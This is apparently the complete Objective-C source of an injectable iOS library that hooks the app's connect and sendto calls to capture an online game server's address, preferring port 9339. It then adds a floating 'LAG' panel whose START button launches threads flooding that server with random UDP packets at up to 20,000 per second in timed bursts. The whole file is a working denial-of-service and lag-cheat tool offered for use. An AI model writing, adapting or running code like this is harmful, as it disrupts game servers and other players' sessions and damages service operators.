#import <UIKit/UIKit.h>
#import <sys/socket.h>
#import <sys/ioctl.h>
#import <netinet/in.h>
#import <pthread.h>
#import <time.h>
#import <stdlib.h>
#import <unistd.h>
#import "fishhook.h"

static struct sockaddr_in gTarget;
static volatile BOOL gHasTarget = NO;
static volatile BOOL gRunning = NO;
static volatile int  gPkts = 0;
static int gPps = 4000, gOnMs = 250, gOffMs = 750;
#define kThreads 2

static UILabel *gStatus = nil;
static void setup(void);

static void noteAddr(const struct sockaddr *sa, socklen_t len) {
    if (!sa || sa->sa_family != AF_INET || len < sizeof(struct sockaddr_in)) return;
    const struct sockaddr_in *in = (const struct sockaddr_in *)sa;
    uint16_t port = ntohs(in->sin_port);
    if (port == 0 || port == 53) return;
    if (!gHasTarget || port == 9339) {
        gTarget = *in;
        gHasTarget = YES;
        uint32_t a = ntohl(in->sin_addr.s_addr);
        dispatch_async(dispatch_get_main_queue(), ^{
            if (gStatus) gStatus.text = [NSString stringWithFormat:@"server %u.%u.%u.%u:%u",
                (a >> 24) & 255, (a >> 16) & 255, (a >> 8) & 255, a & 255, port];
        });
    }
}

static int (*orig_connect)(int, const struct sockaddr *, socklen_t);
static ssize_t (*orig_sendto)(int, const void *, size_t, int, const struct sockaddr *, socklen_t);

static int my_connect(int fd, const struct sockaddr *addr, socklen_t len) {
    noteAddr(addr, len);
    return orig_connect(fd, addr, len);
}

static ssize_t my_sendto(int fd, const void *buf, size_t n, int flags,
                         const struct sockaddr *addr, socklen_t len) {
    if (addr) noteAddr(addr, len);
    return orig_sendto(fd, buf, n, flags, addr, len);
}

static void *sender(void *arg) {
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return NULL;
    int nb = 1; ioctl(fd, FIONBIO, &nb);
    int sz = 1 << 20;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sz, sizeof(sz));

    uint8_t buf[1400];
    arc4random_buf(buf, sizeof(buf));
    int perThread = MAX(1, gPps / kThreads);
    struct timespec tick = {0, (long)(1e9 / perThread)};

    while (gRunning) {
        struct timespec now, end;
        clock_gettime(CLOCK_MONOTONIC, &now);
        end = now;
        end.tv_nsec += (long)gOnMs * 1000000L;
        while (end.tv_nsec >= 1000000000L) { end.tv_sec++; end.tv_nsec -= 1000000000L; }

        do {
            sendto(fd, buf, sizeof(buf), 0, (struct sockaddr *)&gTarget, sizeof(gTarget));
            gPkts++;
            if ((gPkts & 31) == 0) arc4random_buf(buf, 64);
            if (!gRunning) break;
            nanosleep(&tick, NULL);
            clock_gettime(CLOCK_MONOTONIC, &now);
        } while (now.tv_sec < end.tv_sec ||
                 (now.tv_sec == end.tv_sec && now.tv_nsec < end.tv_nsec));

        if (gOffMs > 0) usleep(gOffMs * 1000);
    }
    close(fd);
    return NULL;
}

@interface LaggerVC : UIViewController
@end

@implementation LaggerVC {
    UIButton *_fab;
    UIView *_panel;
    UILabel *_tgt, *_rate;
    UISlider *_pps, *_on, *_off;
    UIButton *_go;
    BOOL _open;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.clearColor;

    _fab = [[UIButton alloc] initWithFrame:CGRectMake(0, 0, 58, 58)];
    _fab.backgroundColor = [UIColor colorWithRed:0.35 green:0.15 blue:0.55 alpha:0.85];
    _fab.layer.cornerRadius = 29;
    _fab.layer.borderWidth = 2;
    _fab.layer.borderColor = UIColor.whiteColor.CGColor;
    [_fab setTitle:@"LAG" forState:UIControlStateNormal];
    _fab.titleLabel.font = [UIFont boldSystemFontOfSize:15];
    [_fab addTarget:self action:@selector(togglePanel) forControlEvents:UIControlEventTouchUpInside];
    [_fab addGestureRecognizer:[[UIPanGestureRecognizer alloc] initWithTarget:self action:@selector(drag:)]];
    [self.view addSubview:_fab];

    _panel = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 250, 210)];
    _panel.backgroundColor = [UIColor colorWithWhite:0.08 alpha:0.92];
    _panel.layer.cornerRadius = 14;
    _panel.hidden = YES;
    [self.view addSubview:_panel];

    _tgt = [self labelAt:12 text:@"in attesa del server..."];
    gStatus = _tgt;
    _rate = [self labelAt:32 text:@"0 pkt/s"];
    _pps = [self sliderAt:58 max:20000];
    _on  = [self sliderAt:104 max:1000];
    _off = [self sliderAt:150 max:2000];
    _pps.value = gPps; _on.value = gOnMs; _off.value = gOffMs;

    _go = [UIButton buttonWithType:UIButtonTypeSystem];
    _go.frame = CGRectMake(12, 168, 226, 34);
    [_go setTitle:@"START" forState:UIControlStateNormal];
    _go.backgroundColor = [UIColor colorWithRed:0.2 green:0.55 blue:0.3 alpha:1];
    _go.layer.cornerRadius = 8;
    [_go setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    [_go addTarget:self action:@selector(toggleFlood) forControlEvents:UIControlEventTouchUpInside];
    [_panel addSubview:_go];

    [NSTimer scheduledTimerWithTimeInterval:0.5 repeats:YES block:^(NSTimer *t) {
        self->_rate.text = [NSString stringWithFormat:@"%d pkt/s", gPkts * 2];
        gPkts = 0;
    }];
}

- (UILabel *)labelAt:(CGFloat)y text:(NSString *)t {
    UILabel *l = [[UILabel alloc] initWithFrame:CGRectMake(12, y, 226, 18)];
    l.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightRegular];
    l.textColor = UIColor.whiteColor; l.text = t;
    [_panel addSubview:l];
    return l;
}

- (UISlider *)sliderAt:(CGFloat)y max:(float)m {
    UISlider *s = [[UISlider alloc] initWithFrame:CGRectMake(12, y, 226, 30)];
    s.minimumValue = 0; s.maximumValue = m;
    [s addTarget:self action:@selector(changed) forControlEvents:UIControlEventValueChanged];
    [_panel addSubview:s];
    return s;
}

- (void)changed {
    gPps = (int)MAX(500, _pps.value);
    gOnMs = (int)MAX(50, _on.value);
    gOffMs = (int)_off.value;
}

- (void)drag:(UIPanGestureRecognizer *)g {
    CGPoint d = [g translationInView:self.view];
    _fab.center = CGPointMake(_fab.center.x + d.x, _fab.center.y + d.y);
    [g setTranslation:CGPointZero inView:self.view];
    [self placePanel];
}

- (void)placePanel {
    CGRect f = _panel.frame;
    f.origin.x = MIN(MAX(8, _fab.center.x - 125), self.view.bounds.size.width - 258);
    f.origin.y = _fab.center.y + 36;
    if (f.origin.y + f.size.height > self.view.bounds.size.height - 20)
        f.origin.y = _fab.center.y - 36 - f.size.height;
    _panel.frame = f;
}

- (void)togglePanel {
    _open = !_open;
    _panel.hidden = !_open;
    if (_open) { _fab.center = CGPointMake(self.view.bounds.size.width - 50, 130); [self placePanel]; }
}

- (void)toggleFlood {
    if (gRunning) {
        gRunning = NO;
        [_go setTitle:@"START" forState:UIControlStateNormal];
        _fab.backgroundColor = [UIColor colorWithRed:0.35 green:0.15 blue:0.55 alpha:0.85];
        return;
    }
    if (!gHasTarget) {
        _tgt.text = @"nessun server: entra in partita";
        return;
    }
    gPkts = 0; gRunning = YES;
    [_go setTitle:@"STOP" forState:UIControlStateNormal];
    _fab.backgroundColor = [UIColor colorWithRed:0.7 green:0.15 blue:0.15 alpha:0.9];
    for (int i = 0; i < kThreads; i++) {
        pthread_t t; pthread_create(&t, NULL, sender, NULL); pthread_detach(t);
    }
}
@end

@interface PassWindow : UIWindow @end
@implementation PassWindow
- (UIView *)hitTest:(CGPoint)p withEvent:(UIEvent *)e {
    UIView *v = [super hitTest:p withEvent:e];
    return (v == self.rootViewController.view) ? nil : v;
}
@end

static UIWindow *gWin = nil;

static void setup(void) {
    if (gWin) return;
    UIWindowScene *sc = nil;
    for (UIScene *s in UIApplication.sharedApplication.connectedScenes)
        if ([s isKindOfClass:UIWindowScene.class]) { sc = (UIWindowScene *)s; break; }
    if (!sc) return;
    gWin = [[PassWindow alloc] initWithWindowScene:sc];
    gWin.windowLevel = UIWindowLevelAlert + 100;
    gWin.backgroundColor = UIColor.clearColor;
    gWin.rootViewController = [LaggerVC new];
    gWin.hidden = NO;
}

__attribute__((constructor)) static void bl_init(void) {
    struct rebinding rb[2] = {
        {"connect", (void *)my_connect, (void **)&orig_connect},
        {"sendto",  (void *)my_sendto,  (void **)&orig_sendto},
    };
    rebind_symbols(rb, 2);
    for (int i = 0; i < 40; i++)
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.5 * i * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{ setup(); });
}
